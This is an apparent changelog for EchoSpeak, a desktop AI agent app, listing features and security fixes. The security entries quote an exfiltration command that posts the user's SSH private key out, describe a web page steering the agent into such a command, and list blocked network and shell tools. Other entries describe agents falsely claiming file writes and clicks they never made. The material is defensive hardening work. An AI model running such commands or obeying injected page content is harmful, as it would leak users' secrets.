  * A refused argument is a plain failure, not an unknown effect.
  * A held resource becomes a "Not run" tool result instead of a crashed turn.
  * A task's own dev server no longer blocks its next edit.
  * Legacy failure strings, including every skill's `❌ Failed…`, are recorded as failures.
  * Webhook bodies reach routines as outside content.
* Lighter chat:
  * Questions create no work records.
  * Plain group questions skip the extra judge call.
  * Local models get an everyday tool focus (32 → 19 schemas by default).
  * Your name and Remember conversations take effect.
  * Finished ledger history ages out after 30 days.
* GitHub issue → fix → pull request:
  * New `github_create_pull_request` tool: asks every time, never merges.
  * New bundled `github-issue-to-pr` skill.
  * `gh` writes ask in the terminal.
  * Fixes unasked GitHub comment, Calendar and Notion writes.
  * The installer bundles the skill libraries.
* Windows-safe file replacement across all settings writers. Same-tick chat turns keep their order.
* 11.10.7's update text was corrected; its binaries are unchanged.
* See [release notes](docs/releases/v11.10.8.md) and the [system review](docs/research/system-review-2026-10-27.md).

## v11.10.7 — 2026-10-27

* Native agent work foundation: durable work, recoverable approvals, resource admission and tracked delivery. See [release notes](docs/releases/v11.10.7.md).

## v11.10.6 — 2026-10-25

* Keeps the Code composer visible for disconnected Codex, Claude and ACP; adds Chat-style reported-model picking, isolated native model bindings and visible original-harness replies.

* Repairs a packaged startup failure caused by xterm 6 shadowing a frozen inherited property. Keeps prototype protection enabled, adds visible startup recovery, and verifies a real installed Windows launch.
* Adds titlebar workspace details, bottom-terminal and sidebar controls; scoped file/preview/PR/usage/activity surfaces; real Windows ConPTY terminals with tabs/splits; and reviewed Git actions.
* Centers and compacts Chat/Code welcome and composer layouts within the remaining workspace.
* Keeps agent worktrees, writer leases, privacy/process cleanup, credential filtering and selected-file review boundaries.
* See [technical notes](docs/releases/v11.10.6.md) and [visual walkthrough](artifacts/releases/v11.10.6.html). Local package checks and publication remain separate.

## Unreleased — Echo Code external runtimes

* Connects Codex through its official app-server with native sign-in, sessions, models, streaming and correlated approvals.
* Adds separate Git worktrees, writer leases, inspected diffs and bounded rollback with recovery copies. Rolled-back sessions cannot resume against stale native history.
* Adds the optional pinned Claude Agent SDK with separate API authentication and every-tool approval hooks, plus ACP v1 for owner-selected, preauthenticated agents with native tools.
* Stops owned Windows process trees on privacy changes, trust withdrawal and Stop everything. Private/Offline blocks external launches. Live account/model and signed installer acceptance remain pending. [Implementation record](docs/research/echo-code.md#phases-25-external-coding-runtimes).

## v11.10.5 — 2026-10-25

User-facing notes: [EchoSpeak 11.10.5](docs/releases/v11.10.5.md). Technical UI record: [Echo Code and shared workspace](docs/research/echo-code.md#11105-ui-refinement).

* Matches the desktop titlebar to the black sidebar, removes duplicate sidebar branding, places a gray Chat/Code switch beside Search and Collapse, and displays Chats above Agents.
* Aligns the session breadcrumb and Research & activity action in one top row. Empty and populated chats share the same dark background.
* Uses a compact one-line composer that expands with content, removes the surrounding gray dock and inner white focus rectangle, and moves the empty-chat content upward.
* Adds three looping typewriter descriptions with a reduced-motion alternative and no duplicate visible static description.
* Replaces provider initials with one EchoSpeak mark and a searchable list of connected Local/API model catalogs, shared by native Chat and Code. Provider setup remains in Settings. Adds bounded Echo/Codex/Claude marks to the coding runtime selector.
* Centers Echo in voice mode with Listen/Pause and Back to chat; required error and approval UI remains available.

## v11.10.4 — 2026-10-25

User-facing notes: [EchoSpeak 11.10.4](docs/releases/v11.10.4.md). Technical records: [Echo Code](docs/research/echo-code.md) and [security implementation](docs/research/security-audit-2026-10-25.md).

* Adds a native Echo Code workspace with attached-project files, coding sessions and a task draft that continues through Echo's existing composer and tools.
* Adapts the supplied workspace reference throughout Chat and Code: charcoal surfaces, compact controls, searchable model/provider/favorites popup and keyboard-accessible reasoning menu. Saved themes and existing voice controls remain available.
* Hardens dependencies, child-process Git/npx defaults, project instructions, malformed HTML handling, skill proposal approvals, updater signatures and CI. The Python build environment is hash-pinned and checked before packaging.
* External Codex, Claude Code and ACP execution remains unavailable. Native Echo is the only runnable coding harness in this release.
* Gives this change its own release version instead of reusing the already published 11.10.3 tag. Publishing remains a separate action after owner acceptance.

## v11.10.3 — 2026-10-25

User-facing notes: [EchoSpeak 11.10.3](docs/releases/v11.10.3.md). Technical notes: [Computer control, skills and your folder](docs/research/computer-control-2026-10-25.md). 11.10.2 was never published; 11.10.3 includes it.

* **Computer control notices when it's stuck.** From the 11.10.1 Minecraft run, where a 4B model spent ten minutes on the main menu:
  * Desktop tools' failures ("Control not found.", "Click failed") now count as failures, not successes. "Not found" says why: a game or canvas app draws its own buttons, so click them with `computer_action` at the point you see.
  * `vision_qa` only looks. Asked to "click", it says nothing was clicked and gives the `computer_action` call to make.
  * A screenshot of a window with no named controls says so, and how to act on it.
  * After 3 looks in a row without an action, or 2 actions in a row that changed nothing, Echo is told to act, change approach, or tell you what's blocking it.
* **Skills Echo can draft.** `propose_skill` saves the steps that worked (for example how to set up a world in a particular game) as a draft skill. It waits in Settings › Skills until you approve it.
* **More skills to add.** Settings › Skills lists the bundled **desktop-apps-and-games** skill, plus skills in `~/.echospeak/skills`, `~/.agents/skills`, `~/.claude/skills` and `~/.codex/skills`. Adding one copies it in for review.
* **`~/.echospeak`, like `~/.claude` and `~/.codex`.** EchoSpeak creates `%USERPROFILE%\.echospeak` with an `AGENTS.md` for your standing instructions and a `skills` folder. The attached project's `AGENTS.md` (or `CLAUDE.md`) is read too, up to 32 KiB together.
* **Terminal on This PC works like the sandbox.**
  * Echo is told which programs are installed (git, node, python or py, …) and how PowerShell differs from bash.
  * With Git for Windows installed, `shell="bash"` runs Git Bash on this PC, with the same commands as the sandbox.
  * Failure hints turn bash habits into PowerShell, and explain that grep's exit code 1 means "no match".
  * `find -delete`, `shred` and `truncate` now ask on this PC, as they did in the sandbox.
* Fix: an 11.10.2 reminder test depended on the date it was written.

## v11.10.2 — 2026-10-23

User-facing notes: [EchoSpeak 11.10.2](docs/releases/v11.10.2.md). Technical notes: [Reminders and the tray](docs/research/reminders-2026-10-23.md).

* **Reminders.** Ask Echo "remind me Sunday at 4 about the Raptors game", "in 20 minutes", or "every weekday at 8". It sets the reminder and says the exact time back.
  * Reminders can be one-time or repeating (daily, weekdays, weekly, monthly). You can list them, and cancel them by id or by words from the message.
  * They're built on Routines. A reminder is a Routine with a new one-time trigger (`once`, `run_at`), so it uses the same scheduler and shows on the Routines page with a Cancel button.
  * A plain reminder posts "⏰ Reminder: …" into the chat where you set it, with **no model call**, so it works even when the model isn't running.
  * A reminder can also carry a task ("then check the final score"). That task runs the agent unattended, like any routine.
  * It waits while its chat is mid-reply and under Stop everything. If EchoSpeak was closed at the due time, the reminder arrives at the next start, marked late.
  * Under the Rule of Two, a task reminder set after reading web or app content asks first.
* **Windows notifications.** Reminders, and routine results sent to "desktop", show as Windows notifications. The desktop shell (`tauri-plugin-notification` 2.4.0) polls the local service every 5 seconds, so notifications arrive while the window is hidden. Discord and Telegram receive reminders too, when they're set up.
* **Keep running in the tray** (Settings › General, off by default). With it on, closing the window (its X, Alt+F4 or the taskbar) hides EchoSpeak to the system tray under Show hidden icons, instead of quitting. The local service, scheduler and notifications keep running.
  * Clicking the tray icon reopens EchoSpeak, and so does launching it again.
  * The tray menu has **Open EchoSpeak** and **Quit EchoSpeak**. Quitting stops the local service as before.
  * Turning the setting off while hidden brings the window back.
* The open chat refreshes when a reminder lands in it. In a plain browser, reminders show as browser notifications.

## v11.10.1 — 2026-10-22

User-facing notes: [EchoSpeak 11.10.1](docs/releases/v11.10.1.md). Technical notes: [Live test](docs/research/live-test-2026-10-22.md), [Execution evidence](docs/research/harness-evidence-2026-10-22.md), [Search models](docs/research/embeddings-2026-10-22.md).

* **Search by meaning, one card.** Settings › Memory & documents › **Search by meaning** replaces the old provider select, model field and separate installer. The choices are:
  * Keywords only;
  * Fast · English (all-MiniLM-L6-v2, 90 MB);
  * **Better · 100+ languages, longer text** (EmbeddingGemma-300M, 4-bit ONNX, about 220 MB, 2K-token inputs instead of 256);
  * Use LM Studio, which lists LM Studio's embedding models and suggests Qwen3-Embedding-0.6B;
  * Cloud · OpenAI, only when a key is set.

  One button downloads what's needed (pinned revisions; Offline mode refuses), saves the choice, and re-indexes memories and documents right away, with no restart. Tool search picks up the new model too.
* **Sharper results for English documents.** Document reranking now runs on a 24 MB ONNX cross-encoder (ms-marco-MiniLM-L6-v2, 8-bit) on the runtime the app already ships. Before, it needed PyTorch, which the installed app doesn't include, so it could never turn on. It reads English, and the switch says so.
* **Fix: uploading a document failed.** Uploading with document search on called a method EchoSpeak's own vector store lost when LangChain was removed in 11.8. Uploads work again. The tests that would have caught it skipped on machines without the `onnx` package; the search tests now skip only the parts that need it, and a new regression test runs everywhere.

* **Execution evidence.** Every tool call now ends with one recorded outcome, set where it's decided: ran, failed, no visible effect, refused, denied, held or skipped. It also records what the harness observed: files on disk after a write or delete, a command's exit code and where it ran, the screen change after a click.
  * The refusal breaker, the "I've done it" checks, learning's grading, traces and tool-run records all read this record, instead of matching phrases in the result text.
  * A write a tool reports that isn't on disk becomes a failure.
  * A click that changed nothing shows "No visible change on screen", and a reply saying the Start menu opened is challenged.
* **Commands on this PC ask when the sandbox isn't running.** In Auto terminal mode, a silent fallback to this PC because Docker is down now asks for ordinary commands, like a command sent to this PC on purpose. "Always allow" for ordinary commands on this PC, and Autonomous mode, still cover it. Choosing This PC explicitly is unchanged.

* **Blocked apps hold in the terminal too.** A command that runs a blocked app (`regedit`, `start regedit`, `cmd /c "C:\Windows\regedit.exe"`) is refused outright. Before, it reached an approval card, because only open_application checked the list.
* **No more "I've written mics.md" without a write.** A message that says a named file was written now needs a tool that wrote a file by that name. This is checked even when the message also calls tools, which is where the false claim came from. Research workers no longer count as something that changed. Their report says nothing has been saved yet.
* **"On this PC" means this PC.** When the request says to run something on this PC, terminal calls without a destination run on this PC (still with approvals), not in the sandbox.
* **Clicks land, and misses are noticed.** A screenshot now lists the named controls Windows reports, with their exact points in the screenshot (for example `Start [392, 704]`): the taskbar, plus the window you're working in. After every computer_action, Echo is told how much of the screen changed; "the screen looks unchanged" means the click probably missed. The tool also teaches keys for Windows itself (win opens Start). A 4B model had guessed the Start button's position, hit empty taskbar, and said the menu opened.
* **Research workers: deep research only, all at once.** spawn_workers is offered on Ultra effort or when you ask for in-depth or many-source research, not for a quick comparison. Workers run at the same time by default. Settings › Agent › **Workers one at a time** is there for PCs that run short on memory. Workers sharing one local GPU get proportionally more time.

## v11.10.0 — 2026-10-21

* **Edits that survive small models.** When `file_edit`'s text isn't in the file exactly, it looks again ignoring trailing spaces, then indentation, then curly quotes and dashes (Codex's matching passes). The edit applies only if exactly one place matches, re-indented to the file, and the result says how it matched. A 4B Glados failed the same 40-line edit four times over a 13-space indent and a trailing space; that edit now applies first try.
* A miss shows the first line that differs, file and yours side by side with spaces visible, and which lines to re-read. After two misses on a file under 200 lines, it suggests rewriting the file whole.
* `file_edit`'s description now asks for small edits (2-5 lines) with exact indentation, and re-reading just those lines after a miss, the habits Claude Code's Edit tool teaches.
* Builders on a local model (Glados, or any agent titled Builder) see only their file, terminal and team tools; the rest load through `find_tools` or by name. Glados on gemma-4-e4b had been offered 58 tools per step.

Audit notes: [Full-system audit, 2026-10-21](docs/research/full-audit-2026-10-21.md), [Harness audit, 2026-10-20](docs/research/harness-audit-2026-10-20.md). Architecture: [docs/research/echospeak-architecture.md](docs/research/echospeak-architecture.md). Manual tests: [docs/TESTING_GUIDE.md](docs/TESTING_GUIDE.md).

* **Security fix: Always allow stays in the app.** A saved grant used to apply to Discord DMs and routines too, so they could run commands on this PC that needed approval in the app. Grants now apply only to chats in the app.
* **Security fix: wrapped commands.** A destructive command inside quotes after `cmd /c`, `pwsh -c`, `node -e` or `python -c` ran on this PC without asking. So did `[IO.File]::Delete`, `fs.rmSync`, `os.system` and `Invoke-Expression`. These now ask first. A script run by name (`python cleanup.py`) still can't be judged, which is why the sandbox matters.
* **Security fix: connected-app output is outside content.** Results of MCP *actions*, and the tool descriptions `find_tools` returns, now count as outside content for the Rule of Two, like MCP reads already did.
* Steering only reaches the agent you're talking to. A research worker or teammate could read your steer instead.
* Stop's queue pause is saved by the backend. Queued messages no longer start by themselves after Stop plus a restart or reconnect. The next message you send, or Run next, clears it.
* After three refused or blocked actions in a row, the agent gets one firm note to stop and explain. After ten in one request, it stops and hands back to you.
* A research worker that runs out of steps gets one more call, without tools, to report what it found.
* Learning no longer counts research-worker runs in agent and model track records, and counts their cloud spend against smart model choice's daily budget when it picked their model. Actions that were switched off, privacy-blocked, held or in Blocked apps are graded "not run" instead of as the agent's failures.

* **Self-knowledge.** Echo's prompt says what it is from the running app: Echo, EchoSpeak version from `version.py`, desktop app or source build, OS, created by Ty (ty0x7), source on GitHub. Saved "current version" claims are left out of recall. The installed app's default folder is Documents, not its install folder, and `project_status` labels what a folder is.
* **Apps.** Allowed apps (a whitelist) is gone: Open apps launches any installed app except **Blocked apps** (new installs block Windows' system-settings tools). Saved Allowed apps became **Favorite apps**, suggestions only. App names reach the prompt only when the request is about apps or the desktop.
* **Always allow and Autonomous.** "Always allow" on an approval saves a revocable grant for that class of action (desktop control, ordinary commands on this PC, sandbox internet, one connected-app action, cloud generation). The **Autonomous** approval mode approves desktop control and ordinary terminal asks itself and holds everything else for you without stalling. Deletes, dangerous commands, sends, identity changes, A2A and outside-content asks are never auto-approved.
* **Queue and steer.** Typing while an agent works no longer cancels it: Enter queues a follow-up (edit or remove it before it runs), Steer adds to the work in progress at the next safe step. Stop pauses the queue.
* **Research workers (phase 1, off by default).** `spawn_workers` lets the lead send up to six read-only workers in parallel under a shared token budget, with a Workers card, worker episodes in learning, and `scripts/swarm_bench.py` (20 tasks, single vs. swarm at matched tokens). Not yet benchmarked on a real model.

* **Security fix.** Settings › Permissions now holds for the lean runtime's own `file_edit` and `terminal` tools. Through 11.9.3 they ignored **Create and edit files**, **Run terminal commands** and the master switch, all off by default, so a default install could edit files and run commands (on this PC when Docker was unavailable). Native tools are checked when the toolbox is built and again when they run.
* Agents get a "What you can use right now" section built from the live toolbox, permission switches, Private/Offline mode and their toolsets. A call to a tool that's off gets back why and what turns it on, instead of "unknown tool".
* Tool-specific working rules and answer formats leave the prompt when those tools aren't offered. Read-only file access is described as read-only.
* A denied or policy-blocked call isn't asked for again in the same request. Three failures in a row of one tool tell the agent to change approach.
* Learning holds a matching lesson back at random (20% unproven, 10% proven, never the owner's). Lessons no better than their control stay unproven; lessons clearly worse than it are retired or demoted. The Learning page shows "without it: n of m worked".

## v11.9.3 — 2026-10-19

User-facing notes: [EchoSpeak 11.9.3](docs/releases/v11.9.3.md).

* Work shows HTML only, with persistent Widgets/List controls beside search. Markdown, original media and earlier imported reports remain in Files; non-HTML native artifacts and creations remain in their libraries.
* Per-report revisions and retained media prevent unrelated polling updates from clearing previews. Full-width image framing preserves aspect ratios; HTML thumbnails scale to their actual cards.
* Removes project Activity UI and repeated execution queries while retaining chat activity and execution history.
* Adds project display-name and validated local logo editing beside New chat, preserving attached folders and unrelated project metadata.
* Documentation skills and the optional starter follow the attached project's visual identity. Updates remain explicit and reviewed; existing imported custom skills are preserved.
* Updates the current workspace report, guide and release atlas; aligns all release metadata to 11.9.3. The previously planned A2A expansion is not part of this UI release.

## v11.9.2 — 2026-10-18

User-facing notes: [EchoSpeak 11.9.2](docs/releases/v11.9.2.md).

* Refines Voice Settings with one read-aloud provider selection, configuration status and focused Windows/Piper/ElevenLabs/Drama setup using existing controls and themes.
* Adds optional Drama-3 native speech with verified audio.cpp loader support, pinned model downloads and resumable verification, existing-file imports, guided source builds, CPU/CUDA offload and local reference WAVs.
* Reuses speech jobs, chat playback and governed project audio. Cancellation covers pending workers and late results; native process trees are owned and app keys are stripped.
* Keeps first-run voice and creations optional and collapsed; shows the chosen voice at completion without loading weights on startup or blocking chat. All 11.9.0 harness/workspace improvements carry forward; A2A architecture work remains reserved for 11.9.3.
* Includes Fish Audio attribution, separate model terms, a technical audit and architecture diagrams. No live inference or GPU performance claims.

## v11.9.0 — 2026-10-18

User-facing notes: [EchoSpeak 11.9.0](docs/releases/v11.9.0.md).

* Integrates the sixteen harness commits prepared for 11.8.0, preserving ElevenLabs, native Claude computer controls, MCP OAuth/Apps/Tasks, quarantined reading, timing traces, full tool-output handles, signed outbound A2A, the Echo bench and removal of LangChain/legacy approvals.
* Projects open a visual workspace for reports, files, conversations, saved research, artifacts, media, routines and activity. Browsing a project preserves the active chat's context.
* Named Markdown and HTML reports use existing artifact versions, with related files, original images, source-agent details, reported checks and remaining work. Echo can read workspace context and save reports through project-scoped tools.
* Opt-in project sharing uses a validated, versioned file handoff for independent Echo, Codex and Claude Code work. Explicit context export and optional lifecycle receipts do not launch agents, copy transcripts or certify reported results.
* Existing authentication, permissions, untrusted-content policy and artifact sandbox remain active. Imports validate project identity, paths, associations and revision order; private paths and out-of-project references are rejected.
* Carries forward the 11.7.1 screenshot-to-model/chat flow, bounded desktop controls, app-launch permission fixes and chat-wide screen-control approvals.
* Backend, web, desktop, Cargo and Tauri release metadata aligned to 11.9.0. Focused source/UI checks passed; packaged Windows, real-provider and independent-agent workflows still require manual evaluation.
* Release integration fixes: bundled skills use EchoSpeak's native decorator; remote submissions require approval in all modes and legacy replies parse correctly; report bookkeeping cannot verify implementation work; packaging retains workspace resources and excludes retired dependencies.

## v11.8.0 — 2026-10-14

Prepared harness notes: [EchoSpeak 11.8.0](docs/releases/v11.8.0.md). Incorporated into 11.9.0, including the unreleased 11.7.1 below.

* ElevenLabs read-aloud voice (agent/elevenlabs.py): 22 kHz PCM wrapped as WAV, voice picker from /v2/voices, Play sample, privacy component Cloud voice, provider errors shown in plain words; the inert OpenAI audio setting is removed.

* Claude's computer toolset (computer_toolset_20260801) mapped onto the checked executor; one chat grant covers all its actions; a failed action stops its batch; images inside tool results for Claude.
* Desktop control offered where the permission is turned on; 5 s holds, 10 s batches, triple click, horizontal scroll.
* MCP: OAuth sign-in through the SDK's provider with DPAPI token storage and a loopback callback; MCP Apps (io.modelcontextprotocol/ui) in sandboxed frames under declared CSPs; the Tasks extension with polling, progress and cancellation.
* Quarantined reader (agent/lean/quarantine.py), per-turn traces with OTLP export (agent/lean/tracing.py), saved long outputs with read_output (agent/lean/tool_outputs.py).
* Outbound A2A to pinned agents with signed Agent Cards (agent/a2a_trust.py); EchoSpeak's card is signed and /a2a is reachable with only its own key.
* scripts/echo_bench.py: release tasks scored per model and version.
* LangChain removed (agent/tool_decorator.py, agent/vector_store.py); 11.7 indexes convert once without re-embedding.
* Removed: the 9.x approval routes and card, the shadowed legacy screen tools.

## v11.7.1 — not released on its own (included in 11.9.0)

User-facing notes: [EchoSpeak 11.7.1](docs/releases/v11.7.1.md).

* Visual observations shared between model inputs and chat previews; authenticated, chat-scoped image access, bounded context, original downloads and temporary retention.
* Monitor/window capture, reopening allowed images, crop inspection and MCP image-block forwarding through the existing lean tool loop and provider adapters.
* Bounded desktop action batches using capture coordinates, stale-geometry checks, fresh result captures, cancellation and input release. Existing permissions, approvals, privacy and untrusted-input policy remain active.
* Screenshots join the existing artifact/activity/research panel. System check reports computer-tool dependencies. Visual turns keep the configured model rather than using unverified vision routing.
* Screen-guided desktop control (`computer_action`, desktop click/type/hotkey) asks under a new `screen_control` rule when the screen is the only outside content; a "For this chat" grant covers later batches and is audited. Any other outside content keeps Rule of Two, and those approval cards no longer offer a grant that would be ignored.
* Model images fit 1280×768 so provider rescaling never shifts coordinates; image parts merge into the next user message; a model that rejects images gets text notes and the turn continues.
* Desktop shortcuts by exact name launch through Explorer with a clean environment; command hosts on the app list never receive arguments; keys carry scan codes; the control note is no longer appended to every screenshot once control is ready.
* Release metadata updated to 11.7.1. Details and validation limits are in the release notes.

## v11.7.0 — 2026-10-09

User-facing notes: [EchoSpeak 11.7.0](docs/releases/v11.7.0.md).

- **Privacy** (`agent/privacy.py`, `agent/privacy_check.py`, `/privacy/*`, Settings › Privacy):
  - Modes: `privacy_mode` standard | private | offline, `privacy_overrides` per component, and
    `privacy_trusted_hosts`. Components: models, search, web_pages, live_data, connections_catalog,
    remote_connections, downloads, updates, channels, creation, a2a.
  - Gates in the provider stream, the search cascade, `safe_web_retrieval` (every hop), the toolbox
    (`TOOL_COMPONENTS`, `create_media`), integrations, embeddings download, MCP http transports, A2A,
    channel startup and reconcile (`_reconcile_privacy_runtime`), the sandbox network (Offline:
    off) and the desktop update check (`privacyGate.ts`).
  - Backstop: `sys.addaudithook` on `socket.getaddrinfo` and `socket.connect`. In Private/Offline it
    refuses internet destinations that no gate permitted (5-minute host and IP permits, a contextvar
    scope per tool). Standard only counts.
  - In-memory connection log. The check probes local models and SearXNG.
- **Smart model choice** (`agent/learning/routing.py`, `GET /lean/routing`, Settings › Models):
  - Modes: `routing_mode` off | suggest | auto. Settings: `routing_pool`, `routing_auto_agents`,
    `routing_allow_cloud`, `routing_daily_cloud_tokens`.
  - Profiles per (provider, model, kind) from episodes. Episodes gain `error_kind`, `duration_s`,
    `tokens`, `role` and `routed`.
  - Rule: Wilson lower bound (z = 1.28) of at least 5 decided tasks must beat the current mean
    + 0.05. Local wins ties; an unavailable model falls back to an available listed one.
  - `LeanSession._route_model` + `_endpoint_for` override. The note goes in the `agent_start`
    `model_route` and the timeline.
- **Semantic matching** (`agent/semantic.py`): `find_tools` and guide search use the local ONNX
  embedder when installed. `find_integrations` shows the setup history per source id.
- README: Who Echo is for, Run it fully private. Site docs: Private and Offline modes.

## v11.6.0 — 2026-10-08

User-facing notes: [EchoSpeak 11.6.0](docs/releases/v11.6.0.md).

- **Echo Connections** (`agent/integrations.py`, `agent/integration_guides.py`): `find_integrations` (21 guides plus
  the official MCP registry; results must name the app, the vendor's verified domain ranks first, one 15 s registry try),
  `propose_integration` (version pinned, key names only), `check_integration` (state, cause, fix, read-only confirm).
  Owner approval in Settings goes through `_apply_settings_patch` (DPAPI for env/headers) and `mcp_trust.approve`.
- **Deferred tools** (`toolbox.find_tools`): past 12 connected-app tools, schemas load on demand; the loop re-sends
  tools when `schema_version` changes.
- **MCP client**: registry `packageArguments` kept (REA needs `rea-agents mcp`); with trusted hints, tools that are
  explicitly closed-world, non-destructive and idempotent run unasked; trust pin v2 covers annotations (v1 pins upgrade
  once); duplicate structuredContent text dropped.
- **Group jobs**: no token budget by default (`lean_group_token_budget` sets one); budgets count fresh tokens
  (`LeanTurn._account_usage`), not the re-sent conversation; work past the round limit continues while each round
  progresses, with a 60-round ceiling; Continue button on stopped outcomes.

## v11.5.1 — 2026-10-08

User-facing notes: [EchoSpeak 11.5.1](docs/releases/v11.5.1.md). From a security audit of the whole codebase.

- **Rule of Two on host terminals** (`policy.is_external_action`): in host mode every terminal call counts as
  outward-facing, so after untrusted content any command asks. Before, only calls with `where=host` or `network` did,
  and a page could steer an unlisted command (for example `irm -Method Post -Body (gc ~/.ssh/id_rsa) ...`).
- **Risky command list** (`approvals._DANGEROUS_COMMAND`): adds `irm`/`Invoke-RestMethod`, `certutil`, `bitsadmin`,
  `scp`/`sftp`/`ftp`/`ssh`/`nc`, `ri`, `Remove-ItemProperty`, `Clear-Content`/`Set-Content`/`Out-File`,
  `mv`/`move`/`Move-Item`/`ren`, encoded PowerShell, and Python file deletion.
- **Child environments** (`child_env`): every secret EchoSpeak reads is private (it was 10 of 31), plus any
  `ECHOSPEAK_*` key, token or secret. Settings configured for one child pass, except auth keys.
- **DATA_DIR off-limits to file tools** (`tools._safe_file_path`): trust pins, settings, the pause switch and pickled
  indexes can't be read or written by agents (in dev the default file root contained DATA_DIR).
- **Index pinning** (`agent/index_integrity.py`): index.pkl SHA-256 recorded on save, checked before
  `FAISS.load_local`; a tampered file is refused and memory rebuilds from records.
- **Untrusted wrapper** (`policy.wrap_untrusted`): defuses wrapper-like tags in any case, spacing or separator.
- **File roots**: no more project parent folder.
- **Memory tidy**: plans on a snapshot and locks only to apply; length pre-check for big stores.
- **KaTeX**: npm override to 0.19 for rehype-katex and mermaid (npm audit clean).
- Reviewed and sound: API auth (per-launch key, Host and Origin checks), SSRF guards (pinned DNS, public addresses,
  redirect re-checks), media proxy, artifact sandbox, settings redaction, inbound A2A (public role), webhook HMAC,
  Tauri capabilities and CSP, link opening. LangChain advisories affect functions EchoSpeak doesn't call.

## v11.5.0 — 2026-10-08

User-facing notes: [EchoSpeak 11.5.0](docs/releases/v11.5.0.md).

- **ask_user** (`agent/lean/ask.py`): agents ask a question with 2–4 choices (plus free text). It reuses the approval pause
  (`approvals.open_question`), the answer is the tool result, and channels without cards are told to ask in text.
  Chat: `QuestionCard` in `LeanMessage.tsx`, restored from history.
- **Actionable search errors** (`web_search_providers.describe_search_failure`): the cause (missing package, rate limit,
  network), one fallback route, then ask_user. The step row says "Search isn't working". Prompt rule: try one other route,
  then ask; never end on an apology.
- **System check** (`agent/health.py`, `GET /health/capabilities`): web search, page reading, model, speech to text,
  memory search. Shown in Settings › System check and as a startup notice above the chat; the prompt carries a
  known-problems line; startup readiness reports web search.
- **Agent Skills** (`agent/lean/agent_skills.py`): open SKILL.md folders; names and descriptions in the prompt, `read_skill`
  for the body or files; owner approval pins a folder SHA-256 (any change needs approval again). Import a folder or text,
  or turn an established lesson into a draft. Settings › Skills.
- **Stop everything** (`agent/lean/stop.py`, `/lean/stop-all`, `/lean/resume`): cancels running turns (all sources) and
  waiting approvals, pauses non-interactive sources (routines, channels, A2A) and routine deliveries; persisted.
- **Outbound limits** (`agent/lean/outbound.py`): per-channel 5/minute and 30/hour (`ECHOSPEAK_OUTBOUND_PER_MINUTE`,
  `..._PER_HOUR`) for send tools and routine deliveries.
- **MCP review and pin** (`agent/mcp_trust.py`): config and tool fingerprints; new or changed servers wait for approval,
  tool changes register nothing; existing servers adopted once. `GET /lean/mcp/approvals`, `POST /lean/mcp/{name}/approve`.
- **Replay tests** (`agent/lean/replays.py`, `tests/replays/`, `scripts/replay_eval.py`, `scripts/replay_capture.py`):
  failed chats as cases; offline harness replay in the test suite, live model scoring before releases. Saved timelines keep
  a short, redacted copy of tool arguments.
- **Memory clean-up** (`agent/lean/memory_tidy.py`): daily after 10 idle minutes: merge near-duplicates, retire facts not
  recalled for 90 days (counting from when recall tracking began), flag contradictions. `AgentMemory.note_recalled`.
  Settings › Advanced › Memory › Clean-up.
- **Check step** (`job.check_nudge`): code changed and nothing ran since → asked once to run it or its tests.
- **MCP 2026-07-28**: `mcp>=2.3,<3`. The client works on SDK 1.x and 2.x (`negotiate_auto` discover with legacy fallback,
  paginated params, httpx2, two-value transport streams). The release build requires SDK 2.3+ (`python-env.ps1`).

## v11.4.1 — 2026-10-08

User-facing notes: [EchoSpeak 11.4.1](docs/releases/v11.4.1.md).

- **Root cause:** the release scripts built with the first `python` on PATH, which on the release machine was another agent's virtualenv (Python 3.11). It had PyInstaller but not `ddgs`, `primp`, `lxml` or `trafilatura`. PyInstaller skipped them without failing, so 11.4.0 shipped with no web search and degraded page reading.
- **`apps/desktop/scripts/python-env.ps1` (new):**
  - `Resolve-EchoPython` picks, in order: `-PythonExecutable`, `ECHOSPEAK_PYTHON`, `apps/backend/.venv`, `.venv`, `py -3.12`, then `python`.
  - `Assert-EchoPythonReady` fails the build before PyInstaller runs when a bundle-critical package is missing. It names the packages and the exact `pip install` command.
  - `build-sidecar.ps1`, `build-windows.ps1` and `release-windows.ps1` use both.
- **Self-check** (`apps/desktop/backend/echospeak_backend.py`): the packaged backend now also imports `ddgs`, `primp`, `lxml.html` and `trafilatura`, so a bundle without search or page reading fails the build.

## Website restored to the hero-tweaks version — 2026-10-07

Public site only. `apps/web/src/site` is back to how it was after PR #57: the five-beat front page with little agents wandering behind Echo, the blue highlighter swipe under "Echo", and GitHub next to Download. This undoes the later website changes from #59, #60 and #61 (the orbiting crew, the scroll-driven intro and The Living Workspace) and removes `Workspace.tsx`, `runs.ts` and `runs.test.ts`. The app is unchanged.

## Website: The Living Workspace — 2026-10-07

Public site only (`apps/web/src/site`); the app version is unchanged. Proposal (audit, system, architecture, motion): https://claude.ai/artifact/2XVkaC8GkuPhZm8d2xregb

- **Positioning:** "Meet Echo. Agents that show their work." A personal agent workspace, not a chatbot. The hero keeps the blue line drawing through "Echo" and adds a live step card under him.
- **Four answers:** what it will do, when it asks, how to stop it, what it did. Each answer has a small product visual.
- **Watch a run** (`Workspace.tsx`, `runs.ts`): an interactive workspace with three tasks (research, code, team).
  - The plan, the agent and tool canvas with live hand-off edges, the step trace with live lines and summaries, and an inspector.
  - The code run stops at a `git push` approval until the visitor clicks Allow or Deny. Both paths are covered by tests (`runs.test.ts`).
  - It plays only on screen. With reduced motion it starts finished and moves one step per click.
- **How a run works:** one pinned scroll loop (Recall, Plan, Act, Check, Answer, Learn) with a real-run example for each stage. On phones and with reduced motion it becomes a plain list.
- **Agents, memory, team:**
  - Agents have identity cards: what each can use and what it remembers.
  - Memory shows what it keeps and what it skips.
  - The group chat, plus optional A2A (off by default, needs a key) and learning, labelled Preview.
- **Safety:** six boundaries that match `policy.py`, `approvals.py` and the learning limits, plus a live approval card.
- Header nav: Watch a run, How it works, Agents, Safety, Docs.

## Website intro and scroll story — 2026-10-07

Public site only (`apps/web/src/site`); the app version is unchanged.

- **Intro:** the blue line draws through "Echo" on load, the wordmark gives way to Echo's hello, and the copy arrives line by line as you scroll (`Intro` in `Home.tsx`).
- **Watch me work** is a pinned, full-screen chapter. Scrolling plays each scenario, and the tabs jump to them.
- **Echo's motion is calmer:** the wandering crew and the mood cycling are gone, so Echo no longer twitches between poses.
- **I live on your computer, and I play it safe:** a pinned approval moment (the card arrives, Allow is pressed, then three promises). The desk mockup is removed.
- Reduced motion shows every chapter in its finished state, with no pinning.

## Website motion — 2026-10-07

Public site only (`apps/web/src/site`); the app version is unchanged.

- **Dark mode:** the blue glows are gone (hero, download card, approval card, crew background). The only light is a soft white one behind Echo.
